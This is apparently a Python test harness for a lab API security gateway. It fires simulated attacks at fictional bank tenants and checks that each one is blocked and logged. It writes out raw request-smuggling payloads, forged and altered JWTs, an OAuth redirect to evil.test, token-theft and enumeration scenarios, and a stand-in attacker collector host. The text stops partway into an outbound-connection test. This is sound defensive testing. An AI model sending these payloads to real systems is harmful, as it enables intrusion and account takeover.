"""Usage: python -m lab.attack_simulator seed | attack | scan | ml | degraded <case> [<run>]"""

import hashlib
import os
import socket
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from datetime import UTC, datetime
from uuid import uuid4

import httpx
import jwt
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

from lab.attack_simulator import incident, login, ml, restore, scan, seed
from lab.attack_simulator.world import GATEWAY, http, identity, operator, scenarios, seen, wait_until

failures = 0
BANK_A = {"Host": "bank-a.lab.test"}


def report(name: str, problems: list[str], note: str = "") -> None:
    global failures
    failures += bool(problems)
    print(f"{'FAIL' if problems else 'PASS'}  {name:<46} {'; '.join(problems) or note}", flush=True)


def send(base: str, s: dict, headers: dict) -> httpx.Response:
    content = s.get("body") or ("x" * s["fill"] if "fill" in s else None)
    extra = {"Content-Type": "application/json"} if content else {}
    return http.request(
        s.get("method", "GET"),
        base + s["path"],
        json=s.get("json"),
        content=content,
        headers={**headers, **extra, **s.get("headers", {})},
    )


def analysts() -> dict[str, httpx.Client]:
    return {slug: operator(f"{slug}-analyst") for slug in ("bank-a", "bank-b")}


def event_for(analyst: httpx.Client, request_id: str) -> dict:
    """The decision. Policies that only watch add events of their own."""

    def find():
        found = analyst.get("/events", params={"request_id": request_id}).raise_for_status().json()
        return [e for e in found if e["action"] != "MONITORED"]

    return wait_until(find, seconds=10, what=f"event for request {request_id}")[0]


def attack_once(s: dict, desk: dict[str, httpx.Client]) -> None:
    tenant = s.get("host", "bank-a")
    upstream = s.get("upstream", f"{tenant}-customer")
    headers, problems = identity(s["as"]), []

    if "direct" in s:
        reply = send(f"https://{upstream}:8000", s, headers)
        if reply.status_code != s["direct"] or s.get("leaks", "") not in reply.text:
            problems.append(f"weakness not shown directly: {reply.status_code} {reply.text[:80]}")

    before = seen(upstream)
    reply = send(GATEWAY, s, {"Host": f"{tenant}.lab.test", **headers})
    arrived = seen(upstream) - before
    allowed = s["reason"] == "ALLOWED"
    if reply.status_code != s["expect"]:
        problems.append(f"status {reply.status_code}, expected {s['expect']}")
    if arrived != s.get("arrives", int(allowed)):
        problems.append(f"backend received {arrived} requests")
    if s.get("hides") and s["hides"] in reply.text:
        problems.append(f"the reply contains {s['hides']}")
    if request_id := reply.headers.get("x-request-id"):
        event = event_for(desk[tenant], request_id)
        if (event["reason_code"], event["action"]) != (s["reason"], "ALLOWED" if allowed else "BLOCKED"):
            problems.append(f"event says {event['action']} {event['reason_code']}")
        if event["status_code"] != reply.status_code:
            problems.append(f"event status {event['status_code']}")
    else:
        problems.append("no request ID")
    report(s["name"], problems, f"{reply.status_code} {s['reason']}")


def edge(timeout: float) -> socket.socket:
    """A raw connection to the gateway, inside TLS as every client's is: what is
    sent after the handshake is exactly the bytes given."""
    return login.SECURE.wrap_socket(
        socket.create_connection(("envoy", 8080), timeout), server_hostname="envoy"
    )


def protocol_attacks(desk: dict[str, httpx.Client]) -> None:
    """Requests no HTTP library would send. Envoy refuses them before the gateway."""
    host = "Host: bank-a.lab.test\r\n"
    both = "Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n"
    cases = {
        "Conflicting body lengths": f"POST /api/v1/payments HTTP/1.1\r\n{host}{both}",
        "Encoded slash in path": f"GET /api/v1/accounts%2facc-1002 HTTP/1.1\r\n{host}\r\n",
        "Underscore header": f"GET /api/v1/branches HTTP/1.1\r\n{host}x_user: admin\r\n\r\n",
    }
    platform = operator("platform-admin")

    def logged() -> int:
        # If Envoy stopped before reading the host, the event belongs to no tenant.
        mine = desk["bank-a"].get("/events/statistics").raise_for_status().json()["counts"]
        nobody = platform.get("/platform/events").raise_for_status().json()
        return sum(c["count"] for c in mine if c["reason_code"] == "PROTOCOL_ERROR") + sum(
            e["reason_code"] == "PROTOCOL_ERROR" for e in nobody
        )

    for name, payload in cases.items():
        before, events = seen("bank-a-customer"), logged()
        with edge(5) as s:
            s.settimeout(5)
            s.sendall(payload.encode())
            reply = s.recv(200)
        problems = []
        if arrived := seen("bank-a-customer") - before:
            problems.append(f"backend received {arrived} requests")
        if reply and not reply.startswith(b"HTTP/1.1 400"):
            problems.append(f"unexpected reply {reply[:40]!r}")
        wait_until(lambda n=events: logged() > n, seconds=10, what=f"event for '{name}'")
        report(name, problems, "refused by Envoy, event recorded")


def abandoned_upload(desk: dict[str, httpx.Client]) -> None:
    """Only headers arrive, so nothing may reach the backend or count as allowed."""
    auth = identity("customer-100", sub=f"gone-{uuid4()}")["Authorization"]
    head = f"POST /api/v1/payments HTTP/1.1\r\nHost: bank-a.lab.test\r\nAuthorization: {auth}\r\n"
    before = seen("bank-a-customer")
    with edge(5) as s:
        s.sendall(f"{head}Content-Type: application/json\r\nContent-Length: 50\r\n\r\n{{".encode())
        time.sleep(0.5)

    def found():
        params = {"reason_code": "BODY_INCOMPLETE"}
        return desk["bank-a"].get("/events", params=params).raise_for_status().json()

    event = wait_until(found, seconds=10, what="event for an abandoned upload")[0]
    problems = [] if event["action"] == "BLOCKED" else [f"event says {event['action']}"]
    if seen("bank-a-customer") != before:
        problems.append("a request reached the backend")
    report("Client leaves while sending its body", problems, "nothing forwarded, event recorded")


UNEXPLAINED = {"", "UNINSPECTED", "PROCESSOR_FAILED", "BODY_UNEXPECTED"}


def no_unexplained_events(desk: dict[str, httpx.Client], start: datetime) -> None:
    """Every event must say why, and Envoy must not have answered uninspected.

    Events from before `start` do not count: an earlier run may have stopped services on purpose.
    """
    found = operator("platform-admin").get("/platform/events").raise_for_status().json()
    for analyst in desk.values():
        found += analyst.get("/events", params={"limit": 200}).raise_for_status().json()
        for reason in UNEXPLAINED:  # also among older events than the last 200
            found += analyst.get("/events", params={"reason_code": reason}).raise_for_status().json()
    found = [e for e in found if datetime.fromisoformat(e["occurred_at"]) >= start]
    bad = {e["reason_code"] for e in found} & UNEXPLAINED
    report(
        "Every event has a known reason", [f"found {bad}"] if bad or not found else [], f"{len(found)} events"
    )


def shared_rate_limit(desk: dict[str, httpx.Client]) -> None:
    body = {"from_account": "acc-1001", "to_account": "acc-1003", "amount": 1}
    # A new subject each run, so an earlier run has not used up its limit.
    headers = BANK_A | identity("customer-100", sub=f"burst-{uuid4()}")

    def pay(_):
        # A new connection each time spreads requests over both replicas.
        return http.post(f"{GATEWAY}/api/v1/payments", json=body, headers=headers, timeout=10)

    before = seen("bank-a-customer")
    with ThreadPoolExecutor(20) as pool:
        replies = list(pool.map(pay, range(60)))
    codes = [r.status_code for r in replies]
    ok, limited = codes.count(201), codes.count(429)
    gateways = {event_for(desk["bank-a"], r.headers["x-request-id"])["gateway_id"] for r in replies}
    problems = []
    # 10 at once, plus at most one refilled while the burst runs.
    if not 10 <= ok <= 11 or ok + limited != 60:
        problems.append(f"{ok} allowed, {limited} limited, codes {set(codes)}")
    if seen("bank-a-customer") - before != ok:
        problems.append("backend count differs")
    if len(gateways) < 2:
        problems.append(f"only {len(gateways)} replica took part")
    if not all(r.headers.get("retry-after") for r in replies if r.status_code == 429):
        problems.append("no Retry-After")
    note = f"{ok} allowed, {limited} limited, {len(gateways)} replicas"
    report("60 payments at once, limit 10 (spec 6)", problems, note)


def api_key_lifecycle() -> None:
    admin = operator("bank-a-admin")
    body = {"name": "Nightly report", "roles": ["reporting"]}
    made = admin.post("/credentials", json=body).raise_for_status().json()
    key = made["key"]

    def use(value: str, host: str = "bank-a") -> int:
        headers = {"Host": f"{host}.lab.test", "X-Api-Key": value}
        return http.get(f"{GATEWAY}/api/v1/accounts/acc-1002", headers=headers).status_code

    def settle(code: int) -> None:
        wait_until(lambda: all(use(key) == code for _ in range(12)), what=f"API key to return {code}")

    settle(200)
    problems = []
    if use(key, "bank-b") != 401:
        problems.append("key works at another tenant")
    if use(key[:-1] + ("1" if key[-1] == "0" else "0")) != 401:
        problems.append("altered key accepted")
    admin.post(f"/credentials/{made['id']}/revoke").raise_for_status()
    settle(401)
    if any({"key", "secret_hash"} & c.keys() for c in admin.get("/credentials").json()):
        problems.append("secret is readable")
    report("API key: valid, other tenant, altered, revoked", problems, "200, 401, 401, 401")


def operator_login() -> None:
    """Attacks on the login, through the real identity provider."""
    good = login.Browser()
    callback = good.sign_in("bank-a-analyst")
    cookie = good.http.cookies.get("__Host-aegis-login")
    page = good.open(callback)  # ends on the dashboard's page
    me = good.open(f"{login.CONTROL}/auth/me") if page.status_code == 200 else page
    codes = {}
    late = login.Browser()
    late.http.cookies.set("__Host-aegis-login", cookie)
    codes["code used twice"] = late.open(callback).status_code
    codes["code in another browser"] = (
        login.Browser().open(login.Browser().sign_in("bank-a-admin")).status_code
    )
    codes["no invitation"] = login.Browser().log_in("stranger").status_code - 2  # 403
    for name, options in {"wrong one-time code": {"code": "000000"}, "no second factor yet": {}}.items():
        who = "newcomer" if name == "no second factor yet" else "bank-b-analyst"
        if login.Browser().sign_in(who, **options):
            codes[name] = "logged in"
    problems = [f"{n}: {c}" for n, c in codes.items() if c != 401]
    for name, change in {
        "other redirect": {"redirect_uri": "https://evil.test/"},
        "no PKCE": {"code_challenge": None, "code_challenge_method": None},
    }.items():
        reply = login.Browser().start(**change)
        sent = reply.headers.get("location", "")
        if reply.status_code != 400 and "error=invalid_request" not in sent:
            problems.append(f"{name}: {reply.status_code}")
    form = {
        "client_id": "aegis-console",
        "client_secret": os.environ["AEGIS_OIDC_CLIENT_SECRET"],
        "grant_type": "password",
        "username": "bank-a-admin",
        "password": os.environ["AEGIS_LAB_PASSWORD"],
    }
    if http.post(f"{login.PROVIDER}/realms/aegis/protocol/openid-connect/token", data=form).is_success:
        problems.append("password grant is open")
    if me.status_code != 200 or me.json()["role"] != "security_analyst":
        problems.append(f"a correct login failed: {me.status_code}")
    report("Operator login (password, code, invitation)", problems, "only the full login works")

    # Another login: Keycloak itself dropped the one whose code was used twice.
    good, problems = login.Browser(), []
    if good.log_in("bank-b-reviewer").status_code != 200:
        problems.append("the second login failed")
    began = time.monotonic()
    login.end_everywhere("bank-b-reviewer")
    wait_until(
        lambda: good.open(f"{login.CONTROL}/auth/me").status_code == 401, what="logout at the provider"
    )
    report("Logout at the provider ends the session", problems, f"{time.monotonic() - began:.1f}s")


def operator_boundaries() -> None:
    problems = []
    admin = operator("bank-a-admin")
    policy = admin.get("/policies").json()[0]
    path = f"/policies/{policy['id']}"
    # Try to switch a protection off alone.
    body = {"definition": policy["definition"], "enabled": False, "reason": "attack by one administrator"}
    made = admin.post(f"{path}/versions", json=body).raise_for_status().json()
    version, approval = f"{path}/versions/{made['version']}", {"content_hash": made["content_hash"]}
    analyst = operator("bank-a-analyst")
    foreign = operator("bank-b-reviewer")
    attempts = {
        "activate without approval": (admin.post(f"{version}/activate"), 409),
        "approve own change": (admin.post(f"{version}/approve", json=approval), 409),
        "analyst approves": (analyst.post(f"{version}/approve", json=approval), 403),
        "other tenant approves": (foreign.post(f"{version}/approve", json=approval), 404),
        "use another bank's backend": (
            admin.post("/apis", json={"name": "detour", "upstream": "bank-b-customer"}),
            422,
        ),
        "register a backend": (admin.post("/platform/upstreams", json={}), 403),
        "bank token": (http.get(f"{admin.base_url}policies", headers=identity("bank-admin")), 401),
    }
    problems += [f"{n}: {r.status_code}" for n, (r, want) in attempts.items() if r.status_code != want]
    reviewer = operator("bank-a-reviewer")
    reviewer.post(f"{version}/reject", json=approval).raise_for_status()
    if admin.post(f"{version}/activate").status_code != 409:
        problems.append("a rejected version was activated")
    report("Policy change by one person (spec 14)", problems, "refused in every way")
    chain = admin.get("/audit-logs/verify").raise_for_status().json()
    report(
        "Audit chain is intact", [str(chain)] if chain["first_broken"] else [], f"{chain['entries']} entries"
    )


def password_rules() -> None:
    """The provider refuses passwords that attackers try first, before anyone can choose one."""
    verdicts = login.password_verdicts({
        "13 characters": "tr4-Vq8-mz2xW", "leaked": "qwertyuiopasdfgh", "leaked, other case": "QwertyUiopAsdfgh",
        "names the product": "violet-AEGIS-lantern-42", "names a tenant": "violet lantern bank-a 42",
        "long phrase": "violet lantern harbour 42 finch", "64 characters": "q7" * 32,
    })  # fmt: skip
    wanted = {
        "username": "invalidPasswordNotUsernameMessage", "13 characters": "invalidPasswordMinLengthMessage",
        "leaked": "invalidPasswordBlacklistedMessage", "leaked, other case": "invalidPasswordBlacklistedMessage",
        "names the product": "invalidPasswordRegexPatternMessage",
        "names a tenant": "invalidPasswordRegexPatternMessage", "long phrase": "", "64 characters": "",
    }  # fmt: skip
    problems = [
        f"{name}: {status} {why}"
        for name, (status, why) in verdicts.items()
        if why != wanted[name] or (status == 204) != (not wanted[name])
    ]
    report("Weak, leaked and guessable passwords", problems, "refused by the provider; long phrases accepted")


def revocation() -> None:
    admin = operator("bank-a-admin")
    path, sub, jti = f"{GATEWAY}/api/v1/accounts/acc-1001", f"stolen-{uuid4()}", str(uuid4())
    stolen = BANK_A | identity("customer-100", sub=sub, jti=jti)
    other = BANK_A | identity("customer-100", sub=sub, jti=str(uuid4()))

    def uses(headers: dict) -> set[int]:
        return {http.get(path, headers=headers, timeout=10).status_code for _ in range(8)}

    def revoke(kind: str, value: str, victim: dict) -> float:
        began = time.monotonic()
        body = {"kind": kind, "value": value, "reason": "stolen in a test"}
        admin.post("/revocations", json=body).raise_for_status()
        wait_until(lambda: uses(victim) == {401}, what=f"{kind} revocation")
        return time.monotonic() - began

    problems = [] if uses(stolen) == uses(other) == {200} else ["tokens did not work before"]
    took = revoke("token", jti, stolen)
    if uses(other) != {200}:
        problems.append("another token of the user was refused")
    took = max(took, revoke("subject", sub, other))
    time.sleep(1.1)  # tokens carry whole seconds
    if uses(BANK_A | identity("customer-100", sub=sub)) != {200}:
        problems.append("the user cannot log in again")
    if took > 6:
        problems.append(f"took {took:.1f}s")
    report("Stolen token, then whole user, revoked", problems, f"both gateways refused within {took:.1f}s")


def backends_at_runtime() -> None:
    """A new backend works without a restart. One that points at our own
    control plane is never connected, whoever registered it, and neither is one
    whose certificate is for another name."""
    platform = operator("platform-admin")
    admin, second = operator("bank-a-admin"), operator("bank-a-reviewer")
    run, paths = uuid4().hex[:8], {}
    # The good one comes last: once it works, the others were processed as well.
    # The impostor is the same bank under a name that its certificate lacks (compose.yaml).
    hosts = {"inside": "control-plane", "impostor": "impostor", "good": "bank-a-customer"}
    for kind, host in hosts.items():
        name, paths[kind] = f"probe-{kind}-{run}", f"/probe-{kind}-{run}"
        seed.backend(platform, "bank-a", name, host)
        probe(admin, name, name, deprecated=True)
        seed.activate(admin, second, name, seed.allow(paths[kind], ["GET"], public=True), "Test of routes")
    ask = {kind: lambda p=path: http.get(GATEWAY + p, headers=BANK_A) for kind, path in paths.items()}

    def both_gateways_send_it() -> bool:
        # A gateway without the new policies also says 404, so count arrivals.
        before = seen("bank-a-customer")
        for _ in range(12):
            ask["good"]()
        return seen("bank-a-customer") - before >= 12

    wait_until(both_gateways_send_it, what="new backend")
    # 404 would be the control plane's own answer.
    codes = [ask["inside"]().status_code for _ in range(8)]
    problems = [] if set(codes) == {503} else [f"got {set(codes)}"]
    report("Backend that points at our control plane", problems, "never connected; a real one is")
    arrived = seen("bank-a-customer")
    codes = [ask["impostor"]().status_code for _ in range(8)]
    problems = [] if set(codes) == {503} else [f"got {set(codes)}"]
    if seen("bank-a-customer") != arrived:
        problems.append("requests arrived")
    report(
        "Backend with a certificate for another name", problems, "sent nothing; under its own name it works"
    )
    old = f"GET {paths['good']}"
    wait_until(
        lambda: ask["good"]() and alerts_about(admin, old, "deprecated_endpoint"), what="deprecation alert"
    )
    report("Use of a deprecated endpoint", [], "reported")


def dry_run() -> None:
    admin, second = operator("bank-a-admin"), operator("bank-a-reviewer")
    policy = next(p for p in admin.get("/policies").json() if p["name"] == "Customers read reports")
    draft = {"definition": {**policy["definition"], "roles": ["auditor"]}, "reason": "Is anyone using this?"}
    path = f"/policies/{policy['id']}/versions"
    made = admin.post(path, json=draft).raise_for_status().json()
    result = admin.post(f"{path}/{made['version']}/dry-run", params={"hours": 1}).raise_for_status().json()
    changes = {(c["before"], c["after"]): c["count"] for c in result["changes"]}
    problems = []
    if list(changes) != [("ALLOWED", "ROLE_REQUIRED")] or not result["unchanged"]:
        problems.append(str(result))
    else:
        example = admin.get(f"/events/{result['changes'][0]['example']}").json()
        if not example["path"].startswith("/api/v1/reports/"):
            problems.append(f"wrong example {example['path']}")
    second.post(
        f"{path}/{made['version']}/reject", json={"content_hash": made["content_hash"]}
    ).raise_for_status()
    note = f"{result['unchanged']} unchanged, {sum(changes.values())} would be refused, {result['unknown']} unknown"
    report("Dry run of a stricter policy", problems, note)


def oversized_reply(desk: dict[str, httpx.Client]) -> None:
    """A reply too large to inspect may hold a hidden field, so it is refused."""
    path, me = "/api/v1/customers/cust-100", identity("customer-100")
    backend = f"https://bank-a-customer:8000{path}"
    name = http.get(backend).json()["name"]
    try:
        http.patch(backend, json={"name": "x" * 300_000}).raise_for_status()
        reply = http.get(GATEWAY + path, headers=BANK_A | me)
    finally:
        http.patch(backend, json={"name": name}).raise_for_status()
    # 500 when Envoy notices the size before it reads the gateway's answer.
    problems = []
    if reply.status_code not in (500, 502) or len(reply.content) > 5000:
        problems.append(f"status {reply.status_code}, {len(reply.content)} bytes")

    def found():
        params = {"reason_code": "RESPONSE_TOO_LARGE"}
        return [e for e in desk["bank-a"].get("/events", params=params).json() if e["path"] == path]

    wait_until(found, seconds=10, what="event for an oversized reply")
    report("Reply too large to inspect", problems, "refused, not passed on unchecked")


def around_the_gateway() -> None:
    """On the backend's own network, with a perfectly valid customer token."""
    url = "https://bank-b-customer:8000/api/v1/accounts/acc-1001"
    token = identity("bank-b-customer")
    now = int(time.time())
    wanted = hashlib.sha256(b"GET /api/v1/accounts/acc-1001").hexdigest()
    claims = {"iss": "aegis-gateway", "aud": "bank-b-customer", "jti": "x", "exp": now + 30, "req": wanted}
    forged = jwt.encode(claims, Ed25519PrivateKey.generate(), algorithm="EdDSA")
    cases = {"none": {}, "forged": {"x-aegis-assertion": forged}, "empty": {"x-aegis-assertion": ""}}
    codes = {name: http.get(url, headers=token | extra).status_code for name, extra in cases.items()}
    question = "https://bank-b-customer:8000/_aegis/owner/accounts/acc-1001"
    codes["ownership question"] = http.get(question, headers=token).status_code
    problems = [f"{n}: {c}" for n, c in codes.items() if c != 401]
    report("Secured bank called without the gateway", problems, "401 with a valid customer token")


def gateways_agree() -> None:
    def settled():
        rows = operator("platform-admin").get("/platform/gateways").raise_for_status().json()
        live = rows[:2]
        return live if len(live) == 2 and live[0]["bundle_seq"] == live[1]["bundle_seq"] else None

    nodes = wait_until(settled, what="both gateways to report the same policies")
    report("Both gateways report the same policies", [], f"bundle {nodes[0]['bundle_seq']}")


def alerts_about(analyst: httpx.Client, who: str, rule: str | None = None) -> list[dict]:
    params = {"entity_id": who} | ({"rule": rule} if rule else {})
    return analyst.get("/alerts", params=params).raise_for_status().json()


def risk_of(analyst: httpx.Client, who: str) -> int:
    rows = analyst.get("/risk", params={"limit": 200}).raise_for_status().json()
    return next((r["score"] for r in rows if r["entity_id"] == who), 0)


def ask(path: str, headers: dict, method: str = "GET", **options) -> int:
    return http.request(method, GATEWAY + path, headers=BANK_A | headers, **options).status_code


PAYMENT = {"from_account": "acc-1002", "to_account": "acc-1001", "amount": 1}


def detected(desk: dict[str, httpx.Client]) -> None:
    """Each attacker is new, so every alert must come from this run."""
    analyst, run = desk["bank-a"], uuid4().hex[:8]

    def enumerate_accounts(me: dict) -> None:
        for n in range(5):
            ask(f"/api/v1/accounts/acc-9{n:03}", me)

    def invalid_requests(me: dict) -> None:
        for wrong in ({"amount": -1}, {"admin": True}):
            ask("/api/v1/payments", me, "POST", json=PAYMENT | wrong)
        ask("/api/v1/payments", me, "POST", content="{")
        for path in ("/api/v1/accounts/acc-1002", "/api/v1/branches"):
            ask(f"{path}?debug=1", me)

    def hammer(me: dict) -> None:
        with ThreadPoolExecutor(10) as pool:
            list(pool.map(lambda _: ask("/api/v1/payments", me, "POST", json=PAYMENT), range(70)))

    def other_functions(me: dict) -> None:
        for _ in range(6):
            ask("/api/v1/admin/users", me)

    took, problems = [], []
    attacks = {
        "object_enumeration": (enumerate_accounts, 85),
        "function_abuse": (other_functions, 70),
        "rate_limit_abuse": (hammer, 40),
        "schema_probing": (invalid_requests, 45),
    }
    for rule, (act, risk) in attacks.items():
        for n in range(3):
            who = f"{rule}-{n}-{run}"
            act(identity("customer-200", sub=who))
            began = time.monotonic()
            wait_until(lambda w=who, r=rule: alerts_about(analyst, w, r), what=f"alert {rule}")
            took.append(time.monotonic() - began)
            act(identity("customer-200", sub=who))  # the attack goes on: still one alert
            time.sleep(1)
            if len(same := alerts_about(analyst, who, rule)) != 1:
                problems.append(f"{len(same)} alerts for one {rule}")
            if abs((got := risk_of(analyst, who)) - risk) > 5:
                problems.append(f"{rule} gives risk {got}, expected {risk}")
            if alerts_about(desk["bank-b"], who):
                problems.append("bank B sees the alert")
    slowest = max(took)
    if slowest > 2:
        problems.append(f"slowest alert took {slowest:.1f}s")
    report("12 attackers raise one alert each", problems, f"slowest {slowest:.1f}s")

    # What an anonymous attacker does counts against the address alone.
    victim, problems = f"victim-{run}", []
    real = identity("customer-200", sub=victim)
    head, claims, signature = real["Authorization"].split(".")
    forged = {"Authorization": f"{head}.{claims}.{signature[::-1]}"}

    def found(rule: str) -> int:
        rows = analyst.get("/alerts", params={"rule": rule}).raise_for_status().json()
        return sum(a["event_count"] for a in rows)

    before = {rule: found(rule) for rule in ("credential_attack", "endpoint_scan")}
    codes = {ask("/api/v1/accounts/acc-1002", forged) for _ in range(30)}
    codes |= {ask(f"/wp-admin/{n}", {}) for n in range(20)}
    if codes != {401, 404}:
        problems.append(f"answers {codes}")
    for rule, count in before.items():
        wait_until(lambda r=rule, n=count: found(r) > n, what=f"alert {rule}")
    if alerts_about(analyst, victim) or risk_of(analyst, victim):
        problems.append("the victim is blamed")
    if ask("/api/v1/accounts/acc-1002", real) != 200:
        problems.append("the victim is locked out")
    report("Forged tokens in a customer's name, and a scan", problems, "address reported, not the customer")


def false_alarms(desk: dict[str, httpx.Client]) -> None:
    """Ordinary customers, each with the mistakes real clients make."""
    run = uuid4().hex[:8]

    def customer(n: int) -> str:
        who = f"normal-{n}-{run}"
        me = identity("customer-200", sub=who)
        for i in range(20):
            ask("/api/v1/accounts/acc-1002", me)
            if i % 5 == 0:
                ask("/api/v1/branches", me)
        match n % 5:
            case 0:  # an old bookmark to an account that is no longer shared
                for _ in range(6):
                    ask("/api/v1/accounts/acc-1001", me)
            case 1:  # two typing mistakes
                for account in ("acc-1020", "acc-1200"):
                    ask(f"/api/v1/accounts/{account}", me)
            case 2:  # an app that sends one wrong field every time
                for _ in range(15):
                    ask("/api/v1/accounts/acc-1002?lang=en", me)
            case 3:  # a link meant for employees
                for _ in range(3):
                    ask("/api/v1/admin/users", me)
            case 4:  # impatient
                for _ in range(20):
                    ask("/api/v1/payments", me, "POST", json=PAYMENT)
        return who

    with ThreadPoolExecutor(10) as pool:
        people = list(pool.map(customer, range(50)))
    marker = f"marker-{run}"  # once its alert is there, earlier ones had time to appear
    for n in range(3):
        ask(f"/api/v1/accounts/acc-9{n:03}", identity("customer-200", sub=marker))
    wait_until(lambda: alerts_about(desk["bank-a"], marker), what="the marker's alert")
    time.sleep(2)
    blamed = [f"{a['rule']} for {p}" for p in people for a in alerts_about(desk["bank-a"], p)]
    report("50 ordinary customers with mistakes", blamed, "no alert")


def probe(admin, name: str, upstream: str, **operation) -> str:
    """A new endpoint at run time. The bank answers it with 404."""
    path = f"/{name}"
    api = admin.post("/apis", json={"name": name, "upstream": upstream}).raise_for_status().json()
    document = {
        "openapi": "3.0.3",
        "info": {"title": name, "version": "1"},
        "paths": {path: {"get": {"responses": {"200": {"description": "ok"}}} | operation}},
    }
    admin.post(f"/apis/{api['id']}/import-openapi", json=document).raise_for_status()
    return path


def risk_decides(desk: dict[str, httpx.Client]) -> None:
    """An attacker is stopped everywhere. The owner of the account can get back in."""
    admin, second, analyst = operator("bank-a-admin"), operator("bank-a-reviewer"), desk["bank-a"]
    run = uuid4().hex[:8]
    path = probe(admin, f"probe-risk-{run}", "bank-a-customer")
    seed.activate(admin, second, f"probe-{run}", seed.allow(path, ["GET"], ["customer"]), "Test of risk")

    def person(name: str, **claims) -> dict:
        return identity("customer-200", sub=f"{name}-{run}", **claims)

    def answers(me: dict) -> set[int]:
        return {ask(path, me) for _ in range(8)}  # enough to meet both gateways

    wait_until(lambda: answers(person("bystander")) == {404}, what="the new endpoint")
    seed.activate(admin, second, f"risk-{run}", seed.risk(path, "enforce"), "Test of risk")

    def settled(me: dict, code: int, what: str) -> float:
        began = time.monotonic()
        wait_until(lambda: answers(me) == {code}, what=what)
        return time.monotonic() - began

    problems = []
    thief = person("thief")
    for n in range(5):
        ask(f"/api/v1/accounts/acc-9{n:03}", thief)
    took = settled(thief, 403, "the attacker to be blocked")
    before = seen("bank-a-customer")
    reply = http.get(GATEWAY + path, headers=BANK_A | thief)
    if seen("bank-a-customer") != before:
        problems.append("a blocked request reached the backend")
    if (reason := event_for(analyst, reply.headers["x-request-id"])["reason_code"]) != "RISK_BLOCKED":
        problems.append(f"event says {reason}")
    if answers(person("thief", acr="mfa", auth_time=int(time.time()) + 1)) != {403}:
        problems.append("a new login undid the block")
    if took > 5:
        problems.append(f"took {took:.1f}s")
    if answers(person("bystander")) != {404}:
        problems.append("someone else at the same address is refused")
    report("Attacker is blocked on another endpoint", problems, f"after {took:.1f}s; others are not affected")

    problems, me = [], person("careless")
    strong_before = person("careless", acr="mfa", auth_time=int(time.time()) - 5)
    for _ in range(10):  # the same foreign object again and again
        ask("/api/v1/accounts/acc-1001", me)
    settled(me, 401, "the challenge")
    header = http.get(GATEWAY + path, headers=BANK_A | me).headers["www-authenticate"]
    if "insufficient_user_authentication" not in header or 'acr_values="mfa"' not in header:
        problems.append(f"challenge says {header}")
    time.sleep(1.1)  # tokens carry whole seconds
    now = int(time.time())
    for name, claims, want in (
        ("strong login before the attack", None, 401),
        ("new login without second factor", {"auth_time": now}, 401),
        ("new login with second factor", {"acr": "mfa", "auth_time": now}, 404),
    ):
        got = answers(person("careless", **claims) if claims else strong_before)
        if got != {want}:
            problems.append(f"{name}: {got}")
    if ask("/api/v1/accounts/acc-1001", person("careless", acr="mfa", auth_time=now)) != 403:
        problems.append("the login gave access to a foreign account")
    report("Suspicious customer logs in again", problems, "only a new, strong login works")

    body = {"entity_kind": "user", "entity_id": f"thief-{run}", "reason": "Penetration test by our team"}
    analyst.post("/risk/resets", json=body).raise_for_status()
    took = settled(thief, 404, "the reset")
    report("Analyst lifts a wrong block", [f"took {took:.1f}s"] if took > 8 else [], f"after {took:.1f}s")


def business_flows(desk: dict[str, httpx.Client]) -> None:
    """Payments that are each allowed, but not together."""
    run, url = uuid4().hex[:8], "/api/v1/payments"

    def pay(me: dict, amount: int = 1, to: str = "acc-1001") -> httpx.Response:
        body = PAYMENT | {"amount": amount, "to_account": to}
        return http.post(GATEWAY + url, headers=BANK_A | me, json=body, timeout=10)

    me, problems = identity("customer-200", sub=f"mule-{run}"), []
    codes = [pay(me, to=f"acc-{2000 + n}").status_code for n in range(6)]
    if 403 in codes[:5] or codes[5] != 403:
        problems.append(f"six recipients: {codes}")
    if pay(me, to="acc-2000").status_code == 403:
        problems.append("a known recipient is refused")
    report("Sixth new recipient in ten minutes", problems, "refused; known recipients still work")

    # Ten payments of 10,000 at once, through both gateways. The day allows 50,000.
    me = identity("customer-200", sub=f"drain-{run}")
    before = seen("bank-a-customer")
    with ThreadPoolExecutor(10) as pool:
        replies = list(pool.map(lambda _: pay(me, 10_000), range(10)))
    refused = [r for r in replies if r.status_code == 403]
    events = [event_for(desk["bank-a"], r.headers["x-request-id"]) for r in replies]
    problems = [] if len(refused) == 5 else [f"{len(refused)} refused"]
    if seen("bank-a-customer") - before != 5:
        problems.append("the backend received another number")
    if {e["reason_code"] for e in events} != {"ALLOWED", "FLOW_LIMIT_EXCEEDED"}:
        problems.append(f"events say { {e['reason_code'] for e in events} }")
    if len({e["gateway_id"] for e in events}) < 2:
        problems.append("only one gateway took part")
    report("Emptying an account with valid payments", problems, "exactly 5 of 10 passed")

    me, problems = identity("customer-200", sub=f"hasty-{run}"), []
    reply = http.get(f"{GATEWAY}/api/v1/reports/rep-2", headers=BANK_A | me)
    if (
        reply.status_code != 403
        or event_for(desk["bank-a"], reply.headers["x-request-id"])["reason_code"] != "FLOW_STEP_MISSING"
    ):
        problems.append(f"without the first step: {reply.status_code}")
    ask("/api/v1/accounts/acc-1001", me)  # refused, so the step did not happen
    if ask("/api/v1/reports/rep-2", me) != 403:
        problems.append("a refused step counts")
    ask("/api/v1/accounts/acc-1002", me)
    if ask("/api/v1/reports/rep-2", me) == 403:
        problems.append("still refused after the first step")
    report("Skipping a step of a process", problems, "refused until the step succeeded")


PROXY = ("10.213.0.250", 3128)
# The partner and the attacker's collector live on the lab's "internet", which only
# Compose has. The Kubernetes smoke test sets this to 0 and says what it skipped.
OUTSIDE = os.environ.get("AEGIS_LAB_OUTSIDE", "1") == "1"
PARTNER, COLLECTOR = "api.partner.test", "collect.attacker.test"


def through_proxy(head: str, then: str = "") -> str:
    """Send raw text to the way out, and more once a tunnel is open."""
    with socket.create_connection(PROXY, 10) as s:
        s.sendall(f"{head}\r\n\r\n".encode())
        reply = s.recv(65536).decode(errors="replace")
        if then and " 200 " in reply.split("\r\n")[0]:
            s.sendall(f"{then}\r\n\r\n".encode())
            while chunk := s.recv(65536):
                reply += chunk.decode(errors="replace")
        return reply


def outbound_connections(desk: dict[str, httpx.Client]) -> None:
    """The simulator plays a backend that an attacker controls."""
    platform, admin, second = (
        operator("platform-admin"),
        operator("bank-a-admin"),
        operator("bank-a-reviewer"),
    )
